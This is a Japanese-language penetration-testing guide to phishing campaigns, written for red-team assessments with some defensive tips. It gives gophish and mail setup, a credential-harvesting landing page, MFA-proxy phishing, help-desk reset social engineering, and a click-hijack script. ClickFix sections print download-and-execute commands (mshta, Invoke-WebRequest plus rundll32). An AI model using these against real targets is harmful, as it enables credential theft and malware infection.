# <span class="translation-source-anchor" id="phishing-methodology"></span>フィッシングの手法

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>手法

1. 被害者の偵察
   1. **被害者のドメイン**を選択する。
   2. 基本的なWeb列挙を行い、被害者が使用している**ログインポータルを検索**し、どれを**なりすます**か**決定**する。
   3. **OSINT**を使って**メールアドレスを見つける**。
2. 環境を準備する
   1. フィッシング評価で使用する**ドメインを購入する**
   2. メールサービス関連レコード（SPF、DMARC、DKIM、rDNS）を**設定する**
   3. VPSに**gophish**を設定する
3. キャンペーンを準備する
   1. **メールテンプレート**を準備する
   2. 認証情報を盗むための**Webページ**を準備する
4. キャンペーンを開始する!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>類似するドメイン名を生成するか、信頼できるドメインを購入する

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>ドメイン名のバリエーション技法

- **キーワード**：元のドメインの重要な**キーワード**を**含む**ドメイン名（例：zelster.com-management.com）。<sup>[[1]](#references)</sup>
- **ハイフン付きサブドメイン**：サブドメインの**ドットをハイフンに置き換える**（例：www-zelster.com）。
- **新しいTLD**：同じドメイン名に**新しいTLD**を使用する（例：zelster.org）
- **ホモグリフ**：ドメイン名の文字を、**見た目が似ている文字**に**置き換える**（例：zelfser.com）。


{{#ref}}
homograph-attacks.md
{{#endref}}
- **文字の入れ替え：** ドメイン名の**2文字を入れ替える**（例：zelsetr.com）。
- **単数形化／複数形化**：ドメイン名の末尾に「s」を追加または削除する（例：zeltsers.com）。
- **文字の省略**：ドメイン名から文字を**1つ削除する**（例：zelser.com）。
- **文字の反復：** ドメイン名の文字を**1つ繰り返す**（例：zeltsser.com）。
- **置換**：ホモグリフに似ていますが、より発見されやすい手法です。ドメイン名の文字を1つ置き換えます。たとえば、キーボード上で元の文字の近くにある文字に置き換えます（例：zektser.com）。
- **サブドメイン化**：ドメイン名の途中に**ドット**を挿入します（例：ze.lster.com）。
- **挿入**：ドメイン名に**文字を挿入**します（例：zerltser.com）。
- **ドットの欠落**：TLDをドメイン名に付け加えます（例：zelstercom.com）。

**自動化ツール**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**ウェブサイト**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>ビット反転

太陽フレア、宇宙線、ハードウェアエラーなどのさまざまな要因により、**保存中または通信中のビットの一部が自動的に反転する可能性**があります。

この概念を**DNSリクエストに適用すると**、**DNSサーバーが受信するドメイン**が、最初にリクエストされたドメインと異なる可能性があります。

たとえば、ドメイン「windows.com」のビットが1つ変化すると、「windnws.com」に変わることがあります。

攻撃者は、被害者のドメインに似た複数のビット反転ドメインを登録し、これを**悪用する**ことがあります。正規のユーザーを自分たちのインフラストラクチャにリダイレクトするのが狙いです。

詳細については、[https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)をご覧ください。<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>信頼できるドメインを購入する

[https://www.expireddomains.net/](https://www.expireddomains.net)で、利用できる期限切れドメインを検索できます。\
購入する期限切れドメインが**すでに良好なSEO評価を得ている**ことを確認するには、次の場所でどのように分類されているかを調べます。

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>メールアドレスの発見

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester)（完全無料）
- [https://phonebook.cz/](https://phonebook.cz)（完全無料）
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

有効なメールアドレスを**さらに見つけたり**、すでに見つけたメールアドレスを**検証したり**するには、被害者のSMTPサーバーに対して総当たり攻撃を試せるか確認します。[メールアドレスの検証・発見方法はこちら](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration)をご覧ください。\
また、ユーザーが**メールにアクセスするためのウェブポータル**を利用している場合は、**ユーザー名の総当たり攻撃**に対して脆弱かどうかを確認し、可能であればその脆弱性を悪用できることも忘れないでください。

## <span class="translation-source-anchor" id="configuring-gophish"></span>GoPhishの設定

### <span class="translation-source-anchor" id="installation"></span>インストール

[https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)からダウンロードできます

ダウンロードして`/opt/gophish`内で解凍し、`/opt/gophish/gophish`\
出力にポート3333の管理者ユーザー用パスワードが表示されます。そのポートにアクセスし、その認証情報を使って管理者パスワードを変更してください。そのポートをローカルにトンネルする必要がある場合があります:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>設定

**TLS証明書の設定**

この手順を始める前に、使用する**ドメインを購入済み**である必要があり、そのドメインが、**gophish**を設定するVPSの**IPアドレス**を**参照する**よう設定されていなければなりません。

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**メールの設定**

まず、次をインストールします: `apt-get install postfix`

次に、以下のファイルにドメインを追加します:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

また、`/etc/postfix/main.cf`内の次の変数も変更します:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

最後に、**`/etc/hostname`** と **`/etc/mailname`** の内容をドメイン名に変更し、**VPSを再起動します。**

次に、`mail.<domain>`を指定してVPSの**IPアドレス**を指す**DNS Aレコード**と、`mail.<domain>`を指す**DNS MXレコード**を作成します

では、メールの送信をテストしてみましょう:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophishの設定**

gophishの実行を停止して、設定しましょう。\
`/opt/gophish/config.json`を以下のように変更します（httpsの使用に注意してください）:

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**gophishサービスの設定**

gophishサービスを作成すると、自動起動でき、サービスとして管理できるようになります。そのため、`/etc/init.d/gophish`ファイルを作成し、次の内容を記述します:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

次のコマンドを実行して、サービスの設定を完了し、動作を確認します:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>メールサーバーとドメインの設定

### <span class="translation-source-anchor" id="wait--be-legit"></span>待機して信頼性を高める

ドメインの運用期間が長いほど、スパムとして検知されにくくなります。そのため、フィッシング評価を行う前に、できるだけ長く（最低1週間）待つ必要があります。さらに、評判の良い分野に関するページを設置すると、ドメインの評価が向上します。

1週間待つ必要がある場合でも、今すぐすべての設定を完了できることに注意してください。

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>逆引きDNS（rDNS）レコードの設定

VPSのIPアドレスからドメイン名に解決されるrDNS（PTR）レコードを設定します。

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Sender Policy Framework（SPF）レコード

新しいドメインに**SPFレコードを設定する必要があります**。SPFレコードが何かわからない場合は、[**こちらのページをお読みください**](../../network-services-pentesting/pentesting-smtp/index.html#spf)。

[https://www.spfwizard.net/](https://www.spfwizard.net)を使ってSPFポリシーを生成できます（VPSマシンのIPを使用してください）。

![フィッシング用ドメインのSPFレコードを生成するためのSPFウィザードフォーム](<../../images/image (1037).png>)

ドメイン内のTXTレコードに設定する内容は次のとおりです。

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>ドメインベースのメッセージ認証、レポート、適合性（DMARC）レコード

新しいドメインに**DMARCレコードを設定する必要があります**。DMARCレコードが何かわからない場合は、[**こちらのページをお読みください**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc)。

次の内容で、ホスト名`_dmarc.<domain>`を指定する新しいDNS TXTレコードを作成する必要があります。

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>DomainKeys Identified Mail（DKIM）

新しいドメインに**DKIMを設定する必要があります**。DKIMレコードが何かわからない場合は、[**こちらのページをお読みください**](../../network-services-pentesting/pentesting-smtp/index.html#dkim)。

このチュートリアルの参考元：[https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)。<sup>[[5]](#references)</sup>

> [!TIP]
> DKIMキーによって生成される2つのB64値を連結する必要があります。
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>メール設定のスコアをテストする

[https://www.mail-tester.com/](https://www.mail-tester.com)を使って確認できます。\
ページにアクセスして、提示されたアドレス宛にメールを送信するだけです。

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

`check-auth@verifier.port25.com`宛にメールを送信し、**応答を読む**ことで、**メール設定を確認する**こともできます（そのためにはポート**25**を**開き**、メールをrootとして送信した場合は、ファイル _/var/mail/root_ で応答を確認する必要があります）。\
すべてのテストに合格していることを確認してください。

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

自分が管理するGmailアカウントに**メッセージを送信**し、Gmailの受信トレイで**メールのヘッダー**を確認する方法もあります。`dkim=pass`が`Authentication-Results`ヘッダーフィールドに含まれているはずです。

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Spamhouseブラックリストからの削除

[www.mail-tester.com](https://www.mail-tester.com)で、ドメインがSpamhouseによってブロックされているかどうかを確認できます。ドメイン/IPアドレスの削除は、こちらから申請できます：[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Microsoftブラックリストからの削除

ドメイン/IPアドレスの削除は、[https://sender.office.com/](https://sender.office.com)から申請できます。

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>GoPhishキャンペーンの作成と開始

### <span class="translation-source-anchor" id="sending-profile"></span>送信プロファイル

- 送信者プロファイルを識別するための**名前を設定します**
- フィッシングメールの送信に使用するアカウントを決めます。候補：_noreply、support、servicedesk、salesforce..._
- ユーザー名とパスワードは空欄のままにできますが、「証明書エラーを無視する」に必ずチェックを入れてください

![GoPhishキャンペーンの作成と開始 - 送信プロファイル：ユーザー名とパスワードは空欄のままにできますが、「証明書エラーを無視する」に必ずチェックを入れてください](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> すべてが正常に動作しているかテストするには、「**テストメールを送信**」機能を使うことをおすすめします。\
>テストによるブラックリスト登録を避けるため、**テストメールは10分メールのアドレスに送信する**ことをおすすめします。

### <span class="translation-source-anchor" id="email-template"></span>メールテンプレート

- テンプレートを識別するための**名前**を設定します
- **件名**を入力します（怪しいものではなく、通常のメールで受け取っても不自然でないものにしてください）
- 「**トラッキング画像を追加**」にチェックが入っていることを確認します
- **メールテンプレート**を作成します（次の例のように変数を使用できます）：

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

**メールの信頼性を高めるため**、クライアントから届いたメールの署名を使用することをおすすめします。候補：

- **存在しないアドレス**にメールを送信し、返信に署名が含まれているか確認します。
- info@ex.com、press@ex.com、public@ex.comなどの**公開メールアドレス**を探してメールを送信し、返信を待ちます。
- **発見した有効なメールアドレス**に連絡し、返信を待ちます

![送信プロファイル - メールテンプレート：発見した有効なメールアドレスに連絡し、返信を待ちます](<../../images/image (80).png>)

> [!TIP]
> メールテンプレートでは**送信するファイルを添付**することもできます。特別に細工したファイルやドキュメントを使ってNTLMチャレンジも窃取したい場合は、[こちらのページ](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md)をお読みください。

### <span class="translation-source-anchor" id="landing-page"></span>ランディングページ

- **名前**を入力します
- ウェブページの**HTMLコードを記述**します。ウェブページを**インポート**することもできます。
- **送信データを取得**と**パスワードを取得**にチェックを入れます
- **リダイレクト先**を設定します

![メールテンプレート - ランディングページ：「送信データを取得」と「パスワードを取得」にチェックを入れる](<../../images/image (826).png>)

> [!TIP]
> 通常はページのHTMLコードを変更し、ローカル環境（Apacheサーバーなどを使用）でテストを繰り返して、**納得のいく結果が得られるまで調整する必要があります。** その後、そのHTMLコードをボックスに入力します。\
> HTMLで**静的リソース**（CSSやJSのファイルなど）が必要な場合は、_**/opt/gophish/static/endpoint**_ に保存できます その後、_**/static/\<filename>**_ からアクセスできます

> [!TIP]
> リダイレクト先には、被害者の正規のメインウェブページに**ユーザーをリダイレクトする**か、たとえば _/static/migration.html_ にリダイレクトし、**回転するインジケーター（**[**https://loading.io/**](https://loading.io)**）を5秒間表示してから、処理が成功したことを示す方法があります**。

### <span class="translation-source-anchor" id="users--groups"></span>ユーザーとグループ

- 名前を設定する
- **データをインポートする**（この例のテンプレートを使用するには、各ユーザーの名、姓、メールアドレスが必要です）

![ランディングページ - ユーザーとグループ：データをインポートする（この例のテンプレートを使用するには、各ユーザーの名、姓、メールアドレスが必要です）](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>キャンペーン

最後に、名前、メールテンプレート、ランディングページ、URL、送信プロファイル、グループを選択してキャンペーンを作成します。URLは被害者に送信するリンクになることに注意してください。

**送信プロファイルを使うとテストメールを送信して、最終的なフィッシングメールがどのように見えるかを確認できます**]:

![ユーザーとグループ - キャンペーン：送信プロファイルを使うとテストメールを送信して、最終的なフィッシングメールがどのように見えるかを確認できます](<../../images/image (192).png>)

準備がすべて整ったら、キャンペーンを開始します!

## <span class="translation-source-anchor" id="website-cloning"></span>ウェブサイトのクローン作成

何らかの理由でウェブサイトをクローンしたい場合は、次のページを確認してください：


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>侵害されたサイト上のC2判定型証明書修復誘導

正規サイトに挿入されたJavaScriptは、Windowsの訪問者と標的ホストにウォータリングホール型の誘導を限定し、ページを差し替える前にオペレーターのエンドポイントをポーリングできます。観測されたあるフローでは、`GET /image-check?t=<datetime>`によってサーバーがIPアドレスと位置情報で訪問者を選別していました。**HTTP 200なら本物のページを表示**し、応答がなければ、ローカライズされた偽のChrome証明書警告に差し替えていました。これはブラウザーのTLSエラーではなく、クライアント側でページを差し替える動作です。C2が利用できない場合に誘導が表示されるため、チェックに失敗してもページはそのままではありません。<sup>[[16]](#references)</sup>

警告内の**証明書をインストール**ボタンを押すと、`POST /report-url`が送信され、`window.location.href`を含むJSONが渡されるとともに、MSIのダウンロードが開始されました。インストーラーの実行には、引き続きユーザーの操作が必要でした。実行後、バックドアは`/register-ip`を送信し、その後そのホストにアクセスした際には、サーバーが通常ページを返せるようになりました。この3つのリクエストから、訪問者の選別、クリック、実行を区別できます。ダウンロードだけでは、インストーラーが実行された証拠にはなりません。<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>バックドアを仕込んだドキュメントとファイル

一部のフィッシング評価（主にレッドチーム向け）では、**何らかのバックドアを含むファイルを送信**することもあります（C2の場合もあれば、認証をトリガーするだけのものの場合もあります）。\
いくつかの例については、次のページをご覧ください：


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>フィッシングによるMFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>プロキシ型MitM経由

前述の攻撃は、本物のウェブサイトを装い、ユーザーが入力した情報を収集するという、非常に巧妙なものです。ただし、ユーザーが正しいパスワードを入力しなかった場合や、偽装したアプリケーションで2FAが設定されている場合、**この情報だけでは、だまされたユーザーになりすますことはできません**]。

[**evilginx2**](https://github.com/kgretzky/evilginx2)のようなツールが役立ちます。[**CredSniper**](https://github.com/ustayready/CredSniper)や[**muraena**](https://github.com/muraenateam/muraena)が役立ちます。これらのツールを使うと、MitM型の攻撃を仕掛けることができます。基本的な攻撃の流れは次のとおりです：

1. 本物のウェブページのログインフォームを**偽装します** ]。
2. ユーザーが**認証情報**を偽のページに**送信**すると、ツールはそれを本物のウェブページに送り、**認証情報が有効かどうかを確認します**。
3. アカウントで**2FA**が設定されている場合、MitMページで入力を求め、**ユーザーが入力**すると、ツールが本物のウェブページに送信します。
4. ユーザーが認証されると、ツールがMitM攻撃を実行している間のやり取りから、攻撃者であるあなたは**認証情報、2FA、Cookie、およびあらゆる情報を取得できます** ]。

### <span class="translation-source-anchor" id="via-vnc"></span>VNC経由

元のページと同じ見た目の**悪意のあるページに被害者を誘導する**代わりに、実際のウェブページに接続したブラウザーを使う**VNCセッション**に誘導したらどうでしょうか？相手の操作を確認し、パスワードや使用されたMFA、Cookieなどを盗むことができます…\
これには[**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC)を使えます。<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>検知されているかを検知する

検知されたかどうかを知る最善の方法のひとつは、**自分のドメインがブラックリストに載っていないか検索する**ことです。掲載されていれば、何らかの形でそのドメインが不審なものとして検知されたということです。\
ドメインがブラックリストに載っているかどうかを簡単に確認するには、[https://malwareworld.com/](https://malwareworld.com)を利用できます。

ただし、被害者が**実際の環境で疑わしいフィッシング活動を積極的に探している**かどうかを知る方法はほかにもあります。詳しくは次をご覧ください。


{{#ref}}
detecting-phising.md
{{#endref}}

被害者のドメインと非常によく似た名前の**ドメインを購入する**、および／または、自分が管理するドメインの**サブドメイン**に対して、被害者のドメインの**キーワード**を**含む** **証明書を発行する**ことができます。**被害者**がそれらに対して何らかの**DNSまたはHTTP通信**を行えば、**不審なドメインを積極的に調べている**と分かるため、十分に目立たないようにする必要があります。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>フィッシングを評価する

[**Phishious** ](https://github.com/Rices/Phishious)を使って、メールが迷惑メールフォルダーに入るのか、ブロックされるのか、それとも正常に届くのかを評価できます。

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>高度な本人確認を伴うアカウント侵害（ヘルプデスクによるMFAリセット）

近年の侵入グループは、メールによる誘導をすっかり省略し、MFAを突破するために**サービスデスク／アカウント復旧の手順を直接狙う**傾向が強まっています。この攻撃は完全に「環境寄生型」です。攻撃者は有効な認証情報を手に入れると、組み込みの管理ツールを使って侵入を広げます。マルウェアは必要ありません。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>攻撃の流れ
1. 被害者の偵察 
   * LinkedIn、データ漏えい、公開GitHubなどから、個人情報や企業情報を収集する。  
   * 経営幹部、IT、財務など、価値の高いアカウントを特定し、パスワード／MFAリセットに関する**ヘルプデスクの具体的な手順**を調べる。
2. リアルタイムのソーシャルエンジニアリング  
   * 標的になりすまして、電話、Teams、チャットでヘルプデスクに連絡する（多くの場合、**発信者番号を偽装**したり、**声を複製**したりする）。  
   * 事前に収集した個人識別情報（PII）を提示し、知識ベース認証を通過する。  
   * 担当者を説得して**MFAシークレットをリセット**させるか、登録済みの携帯電話番号を**SIMスワップ**させる。
3. アクセス直後の行動（実際の事例では60分以内）  
   * ウェブSSOポータルを経由して足掛かりを確保する。  
   * 組み込みツールを使ってAD／AzureADを調査する（バイナリは配置しない）：
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * **WMI**、**PsExec**、または環境内ですでに許可リストに登録されている正規の**RMM**エージェントを使ったラテラルムーブメント。

### <span class="translation-source-anchor" id="detection--mitigation"></span>検知と緩和
* ヘルプデスクによる本人確認情報の復旧を**特権操作**として扱い、追加認証とマネージャーの承認を必須にする。
* 次のイベントを検知してアラートを出す**Identity Threat Detection & Response（ITDR）**／**UEBA**ルールを導入する。  
  * MFA方式の変更と、新しいデバイス／地域からの認証。  
  * 同一のプリンシパルの即時昇格（ユーザーから管理者へ）。  
* ヘルプデスクへの通話を録音し、リセットの前に**登録済みの電話番号への折り返し**を義務付ける。
* 新たにリセットされたアカウントが高権限トークンを自動的に**継承しない**ように、**ジャストインタイム（JIT）／特権アクセス**を実装する。

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>大規模なデセプション攻撃 ― SEOポイズニングと「ClickFix」キャンペーン
一般的な攻撃グループは、**検索エンジンや広告ネットワークを配信経路に変える**大規模攻撃で、手間のかかる作戦のコストを補う。<sup>[[6]](#references)</sup>

1. **SEOポイズニング／マルバタイジング**により、`chromium-update[.]site`のような偽の検索結果が検索広告の上位に表示される。
2. 被害者は小さな**第1段階ローダー**（多くの場合、JS／HTA／ISO）をダウンロードする。Unit 42が確認した例：
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. ローダーはブラウザーのCookieと認証情報データベースを外部に送信し、次に**サイレントローダー**を取得する。このローダーは*リアルタイム*で、次のものを展開するか判断する。
   * RAT（例：AsyncRAT、RustDesk）
   * ランサムウェア／ワイパー
   * 永続化コンポーネント（レジストリのRunキーとスケジュールタスク）

### <span class="translation-source-anchor" id="hardening-tips"></span>セキュリティ強化のヒント
* 新規登録ドメインをブロックし、メールだけでなく*検索広告*にも**高度なDNS／URLフィルタリング**を適用する。
* ソフトウェアのインストールを署名済みMSI／Storeパッケージに制限し、ポリシーによって`HTA`、`ISO`、`VBS`の実行を拒否する。
* ブラウザーがインストーラーを起動する子プロセスを監視する。
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* 第1段階ローダーに悪用されることの多いLOLBins（例：`regsvr32`、`curl`、`mshta`）を探す。

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>TDSへの引き継ぎを伴うダウンロードボタンのクリック乗っ取り
偽のソフトウェア配布サイトの中には、画面に表示されるダウンロード先の`href`は**本物の** GitHub／リリースURLのままにしておきながら、JavaScriptでユーザーの**最初の**操作を乗っ取り、代わりに被害者を**トラフィック分配システム（TDS）** の配信経路へ誘導するものがある。<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

主な特徴：
- このフックは通常、`document`上の**キャプチャフェーズ**（`true`）で実行されるため、サイト側のハンドラーより先に発火します。
- Chromeでは、リダイレクトを有効な**ユーザージェスチャ**に紐付け、ポップアップブロッカーを回避しやすくするため、`click`ではなく`mousedown`を使うことがよくあります。
- 一部の亜種は`about:blank`を先に開いたり、`<a target="_blank">`クリックを合成したりして、後からTDSのURLを割り当てます。
- ブラウザー側の上限値は一般に`localStorage`に保存されるため、**最初のクリック**はマルウェアに到達する一方、更新や再試行では無害そうに見える表示リンクにフォールバックすることがあります。
- TDSは、リファラー、流入ドメイン、地域、ブラウザー／デバイスのフィンガープリント、VPN／データセンターのチェック、クリックのコンテキスト、セッションごとのカウンターによって振り分けることがあり、そのためアナリストによる再現結果は一定しません。

防御側の対策案：
- **表示されている** `href`と、クリック時に生成される**実際の**遷移先を比較します。
- `window.open`、`about:blank`、またはアンカーのクリック合成を伴い、`preventDefault()`と`stopImmediatePropagation()`の両方を呼び出す`document.addEventListener(..., true)`ハンドラーを探します。
- 同じCloudFront／JSステージを読み込む、新たに登録されたソフトウェアダウンロード用ドメインの集まりは、SEOポイズニング／TDSの可能性が高いパターンとして扱います。

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>偽の検証ページを使ったClickFixと、アーカイブを装ったLOLBASのダウンロード
TDSの一部の分岐は、信頼できるWindowsバイナリを実行するよう被害者に指示する偽の検証ページ（Cloudflare/IUAM風）に行き着きます。例：<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe`は、URLが`.7z`アーカイブを装っていても、応答の先頭にある**HTA/VBScriptを実行**します。後ろに付加されたアーカイブデータは、単なるおとりである可能性があります。
- 後続のステージでは、ファイル形式を偽装し続け（PowerShellに`.rtf`、Pythonに`.asar`、パディングしたバイナリを含むZIPなど）、その後**手動のPEマッピング／メモリ内実行**に切り替えることがよくあります。
- こうした攻撃チェーンへの対応では、**最初に成功した実行時のネットワーク情報とメモリを保全**してください。後から再現しても、無害なインストーラー／SFXの経路しか確認できなかったり、ペイロード／鍵の解放が元のTDSセッションに紐付けられていたために失敗したりする可能性があります。

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFixのDLL配布手口（偽のCERT更新）
* 誘い文句：国のCERT勧告を複製したページに**更新**ボタンがあり、段階的な「修正」手順を表示します。被害者は、DLLをダウンロードして`rundll32`経由で実行するバッチを実行するよう指示されます。<sup>[[12]](#references)</sup>
* 確認された典型的なバッチの流れ：
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest`でペイロードを`%TEMP%`に保存し、短いスリープでネットワークのジッターを隠した後、`rundll32`でエクスポートされたエントリポイント（`notepad`）を呼び出します。
* DLLはホストの識別情報を送信し、数分ごとにC2をポーリングします。リモートからのタスクは**base64エンコードされたPowerShell**として届き、ウィンドウを非表示にし、実行ポリシーを回避して実行されます。
  ```powershell
